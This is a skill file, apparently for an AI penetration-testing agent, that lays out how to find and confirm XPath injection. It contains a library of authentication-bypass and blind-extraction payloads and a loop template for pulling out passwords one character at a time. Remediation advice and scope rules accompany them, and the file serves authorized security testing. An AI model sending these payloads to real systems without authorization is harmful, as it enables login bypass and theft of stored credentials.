---
skill: xpath-injection
name: XPath Injection Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-643]
tags: [vapt, injection, xpath, xml]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# XPath Injection

## Purpose
Detect and confirm XPath injection in applications that build XPath queries
from user input (XML-backed authentication, search, product lookup, SAML
attribute checks).

## When to Use
- Endpoint queries an XML datastore (users.xml, products.xml) or an XPath
  expression against an XML document.
- Login forms backed by XML user files.
- Search/filter endpoints returning XML-derived data.
- Error messages mention `XPath`, `XPathExpression`, `javax.xml.xpath`,
  `lxml.etree.XPathEvalError`.

## Preconditions & Signals
- Any boolean-based or error-based login/query endpoint.
- Verbose errors exposing XPath syntax.
- Response differences between `true` and `false` predicates.

## Agent Workflow
1. **Identify injection point** — parameter used in an XPath predicate
   (username, search term, product id).
2. **Baseline** — record normal response length/content for valid and invalid input.
3. **Syntax probe** — send `'`, `"`, `]`, `[`, `(`, `)`. A parser error confirms
   concatenation.
4. **Auth bypass** — try `' or '1'='1` and `admin' or '1'='1` in the username.
5. **Boolean oracle** — if blind, use predicate-based payloads and compare
   response length/content.
6. **Data extraction (blind)** — use `substring()`, `string-length()`, `count()`,
   `name()` to extract node names and values char-by-char.
7. **Confirm** — extract the admin password node (or a canary value) and log it.
8. **Evidence** — record both true and false response pairs plus extracted data.

## Payload Library

**Basic auth bypass**
```
' or '1'='1
' or 1=1 or ''='
admin' or '1'='1
admin' or '1'='1' or '1'='1
' or 'a'='a
```

**Comment / terminator variants**
```
' or '1'='1' --
' or '1'='1' #
' or '1'='1'/*
```

**Parent-axis tricks (bypass length filters)**
```
' or count(parent::*[position()=1])=0 or 'a'='a
' or string-length(name(parent::*[position()=1]))=7 or 'a'='a
```

**Blind boolean**
```
' or substring(//user[1]/password,1,1)='a' and '1'='1
' or string-length(//user[1]/password)>5 and '1'='1
' or count(//user)=1 and '1'='1
```

**Blind char extraction loop (agent template)**
```
for i in 1..40:
  for c in a..zA..Z0..9:
    payload = f"' or substring(//user[1]/password,{i},1)='{c}' and '1'='1"
    if response_matches_true_baseline(payload): record c; break
```

**Error-based**
```
'  -> XPathEvalError / "Invalid expression"
' or 1=1 or '   -> different error
```

**Node enumeration**
```
' or name(/*[1])='users' and '1'='1
' or count(/*[1]/*)>3 and '1'='1
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Login succeeds with `' or '1'='1` | XPath injection confirmed |
| XPath parser error | Injection point confirmed |
| True/false response differs predictably | Blind XPath confirmed |
| Extracted canary matches known value | Exploitation confirmed |

## False Positives
- Generic login failure messages with no timing/length difference.
- WAF block — treat as blocked; retry with encoding.
- Input reflected in JSON, not evaluated as XPath.

## Tooling
`curl`, `Burp Suite` (Intruder for char extraction), custom Python harness,
`xpath-blind` scripts, `wfuzz`.

## Reporting
Include: endpoint, parameter, true/false evidence pair, extracted field,
impact (auth bypass / data disclosure).

## Remediation
- Never concatenate user input into XPath expressions.
- Use parameterized XPath (`XPathExpression` with variables / `lxml`
  `XPath` variables) or a whitelist of allowed node names.
- Encode/escape `'`, `"`, `(`, `)`, `[`, `]`.
- Restrict error output.

## Safety & Rules
- Authorized scope only.
- Extract only a canary field to prove impact; do not dump the full XML store.
- Rate-limit blind extraction loops; log every request.

## References
- OWASP: "XPATH Injection"
- CWE-643
- PortSwigger: "XPath injection"